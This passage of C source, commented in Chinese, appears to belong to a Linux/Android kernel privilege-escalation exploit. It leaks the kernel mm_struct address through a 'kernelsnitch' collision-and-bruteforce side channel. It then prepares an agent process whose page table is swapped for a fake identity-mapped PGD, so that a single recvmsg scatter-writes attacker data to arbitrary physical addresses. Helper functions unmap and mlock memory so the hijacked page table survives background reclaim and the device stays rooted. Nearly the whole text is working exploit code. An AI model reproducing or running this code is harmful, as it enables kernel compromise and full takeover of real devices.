    }
  }

  pr_info("ctrl: v25b vidx=%d window=[%d,%d] seeds=%d sends=%d base=%016zx\n",
          vidx, wlo, whi, seeds, sent_cnt, base);
  for (int i = 0; i < CTRL_N; i++) {
    if (children[i] > 0 || memfds[i] >= 0) ctrl_kill_wait_close(children, memfds, i);
  }
  free(children); free(memfds);
  return base;
}

















/* 验证 chunk=36 连续子进程是否在同一 SLUB slab（页基址相同），
 * 包括大规模批量（2304 子进程）下 chunk 首尾是否仍同页。 */








/* 双写 agent：一次链劫持后，同一 fake PGD（1GB 恒等映射）内连续两次 recv，
 * 分别把数据写到两个物理地址 VA（同一 1GB 块即可）。
 * 子进程：leak 后 recv(s1, va1, n1) -> recv(s2, va2, n2) -> pause 永不退出。 */
/* hijack 前收缩 agent mm：先 munmap 所有 >4MB 的大映射（两个 64GB KS 区、
 * 8MB 线程栈、堆等），再把剩下的小映射（代码/栈/TLS）全部 mlock 成不可回收。
 * 这样 fake PGD 安装后，agent mm 里没有仍挂在 LRU/rmap 的可回收页，
 * 后台 rsc_zram 无法触发 page_vma_mapped_walk 崩溃，设备可稳定保持 root。 */
static void agent_shrink(void) {
  dprintf(2, "wagent2: shrink enter\n"); fsync(2);
  int unmapped = 0, locked = 0, failed = 0;
  unsigned long unmap_mb = 0, lock_kb = 0;
  for (int pass = 0; pass < 2; pass++) {
    dprintf(2, "wagent2: shrink pass%d begin\n", pass); fsync(2);
    FILE *f = fopen("/proc/self/maps", "r");
    if (!f) return;
    char line[512];
    while (fgets(line, sizeof(line), f)) {
      unsigned long st = 0, en = 0, off = 0, inode = 0;
      unsigned int dmaj = 0, dmin = 0;
      char perms[8] = {0}, path[300] = {0};
      int n = sscanf(line, "%lx-%lx %7s %lx %x:%x %lu %299[^\n]",
                     &st, &en, perms, &off, &dmaj, &dmin, &inode, path);
      if (n < 7 || en <= st) continue;
      unsigned long sz = en - st;
      /* 特殊映射（[stack]/[vvar]/[vdso]/[anon:cfi shadow]/[anon:libc_malloc] 等）
       * 绝不能 munmap：CFI shadow 被解映射会让后续间接调用立即崩溃；malloc arena
       * 同理。只解映射 >4MB 且非 "[" 开头的映射 = /dev/zero 的 KS 共享区与
       * 空白路径的匿名线程栈。pass1 再把剩余映射（含 cfi shadow）全部 mlock。 */
      int special = (path[0] == '[');
      if (pass == 0) {
        if (sz > (4UL << 20) && !special) {
          if (munmap((void *)st, sz) == 0) { unmapped++; unmap_mb += sz >> 20; }
        }
      } else {
        /* 只锁小映射：跳过 511MB 的 [anon:cfi shadow] 与残留 /dev/zero 大区，
         * 避免把内存锁死（上轮锁定 2.1GB 范围导致 MemFree 只剩 ~100MB）。 */
        /* 只锁 <=64MB 的剩余映射（跳过 511MB cfi shadow 与 /dev/zero 残留）：
         * 全锁 cfi shadow 会 fault-in 大量内存、反而降低命中率/加速 OOM。 */
        if (sz <= (64UL << 20) && !strstr(path, "/dev/zero")) {
          if (mlock((void *)st, sz) == 0) { locked++; lock_kb += sz >> 10; }
          else failed++;
        }
      }
    }
    fclose(f);
    dprintf(2, "wagent2: shrink pass%d done unmapped=%d mlocked=%d\n",
            pass, unmapped, locked);
    fsync(2);
    if (pass == 0) usleep(100000);
  }
  dprintf(2, "wagent2: shrink unmapped=%d (%luMB) mlocked=%d (%luKB) failed=%d\n",
          unmapped, unmap_mb, locked, lock_kb, failed);
  fsync(2);
}

/* 只锁定 agent mm 的小型映射（栈/heap/代码/数据），跳过 64GB 的 MAP_SHARED
 * 假 futex 区域，避免 mlockall 造成 OOM。目的是让这些页进入 unevictable LRU，
 * 阻止后台 rsc_zram 回收时用 fake PGD 走 rmap 导致 page_vma_mapped_walk Oops。 */
static void agent_mlock_targeted(void) {
  FILE *f = fopen("/proc/self/maps", "r");
  if (!f) return;
  char line[512];
  int locked = 0, skipped = 0;
  unsigned long locked_kb = 0;
  while (fgets(line, sizeof(line), f)) {
    unsigned long s = 0, e = 0, off = 0, inode = 0;
    unsigned int dmaj = 0, dmin = 0;
    char perms[8] = {0}, path[300] = {0};
    int n = sscanf(line, "%lx-%lx %7s %lx %x:%x %lu %299[^\n]",
                   &s, &e, perms, &off, &dmaj, &dmin, &inode, path);
    if (n < 7) continue;
    if (e <= s) continue;
    unsigned long sz = e - s;
    /* 全锁：包括 64GB 共享映射的常驻页（mlock 不会预分配页，只锁已驻留页）。
     * 目的：让 agent mm 的所有页进入 unevictable LRU，彻底阻止回收路径
     * (rsc_zram/kswapd) 用 fake PGD 走 rmap。 */
    if (mlock((void *)s, sz) == 0) { locked++; locked_kb += sz >> 10; }
    else skipped++;
  }
  fclose(f);
  dprintf(2, "wagent2: targeted_mlock locked=%d ranges (%lukB) skipped=%d\n",
          locked, locked_kb, skipped);
}

uintptr_t spawn_dual_write_agent_and_leak(int *out_s1, int *out_s2,
                                          uintptr_t va1, size_t n1,
                                          uintptr_t va2, size_t n2,
                                          pid_t *out_pid) {
  ks_set_pd2156_defaults();
  int cpu = (int)sysconf(_SC_NPROCESSORS_ONLN);
  log_meminfo("dual-before-setup");
  struct kernelsnitch_shared_state *lks =
      kernelsnitch_setup(MM_STRUCT_SZ, MM_ORDER, cpu, KSNITCH_COLLISIONS, 1, 0);
  log_meminfo("dual-after-setup");
  int sp[2];
  SYSCHK(pipe(sp));
  SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, wsock_pair));
  SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, wsock_pair2));
  pid_t ch = SYSCHK(fork());
  if (ch == 0) {
    close(sp[0]);
    close(wsock_pair[1]);
    close(wsock_pair2[1]);
    signal(SIGHUP, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    pin_to_core(CORE);
    kernelsnitch_find_collisions(lks);
    /* 关键：在被 hijack（fake PGD 安装）之前，把本 mm 的所有常驻页 mlock 成
     * 不可回收（unevictable LRU）。否则后台 rsc_zram 回收会遍历这些页的 rmap，
     * 而 rmap 会用到已被替换为 fake 恒等 PGD 的页表 → page_vma_mapped_walk Oops，
     * 设备数秒内重启。shell 的 RLIMIT_MEMLOCK 为 unlimited，可成功。 */
    {
      if (getenv("EXPLOIT_SHRINK") && atoi(getenv("EXPLOIT_SHRINK")) != 0)
        agent_shrink();
      if (getenv("EXPLOIT_MLOCK_TARGET") && atoi(getenv("EXPLOIT_MLOCK_TARGET")) != 0)
        agent_mlock_targeted();
      int mrc = 0, merr = 0;
      if (getenv("EXPLOIT_MLOCK") && atoi(getenv("EXPLOIT_MLOCK")) != 0) {
        mrc = mlockall(MCL_CURRENT | MCL_FUTURE);
        merr = errno;
      }
      dprintf(2, "wagent2: mlockall rc=%d errno=%d (enabled=%d)\n", mrc, merr,
              getenv("EXPLOIT_MLOCK") ? atoi(getenv("EXPLOIT_MLOCK")) : 0);
    }
    char b = 1;
    ssize_t w = write(sp[1], &b, 1); (void)w;
    close(sp[1]);
    /* 关键：用一个 recvmsg + 两个 iovec 在【同一次系统调用内】把数据散射写入
     * 两个物理地址 VA。若分两次 recv，第一次返回用户态后 fake identity PGD
     * 会使进程自身代码/栈映射失效而必死。此处 iovec[1] 长度设为巨量，
     * 拷贝完前 n1+n2 字节后内核继续等待，进程永不返回用户态。 */
    struct iovec iov[2];
    iov[0].iov_base = (void *)va1;
    iov[0].iov_len = n1;
    iov[1].iov_base = (void *)va2;
    iov[1].iov_len = (size_t)0x10000000;
    struct msghdr mh;
    memset(&mh, 0, sizeof(mh));
    mh.msg_iov = iov;
    mh.msg_iovlen = 2;
    ssize_t rr = recvmsg(wsock_pair[0], &mh, MSG_WAITALL);
    (void)rr;
    for (;;) pause();
  }
  close(sp[1]);
  char c = 0;
  ssize_t r = read_timeout_ms(sp[0], &c, 1, 60000);
  close(sp[0]);
  uintptr_t m = (uintptr_t)-1;
  log_meminfo("dual-after-findcoll");
  if (r == 1 && kernelsnitch_found_collisions(lks)) {
    kernelsnitch_bruteforce(lks);
    m = lks->mm_struct;
  }
  log_meminfo("dual-after-bruteforce");
  kernelsnitch_cleanup(lks);
  if (m == (uintptr_t)-1) {
    pr_warning("wagent2: leak failed\n");
    close(wsock_pair[0]); close(wsock_pair[1]);
    close(wsock_pair2[0]); close(wsock_pair2[1]);
    kill(ch, SIGKILL); waitpid(ch, NULL, 0);
    return (uintptr_t)-1;
  }
  pr_success("wagent2: child=%d mm=%016zx va1=%016zx va2=%016zx\n", ch, m, va1, va2);
  *out_s1 = wsock_pair[1];
  *out_s2 = wsock_pair2[1];
  *out_pid = ch;
  return m;
}
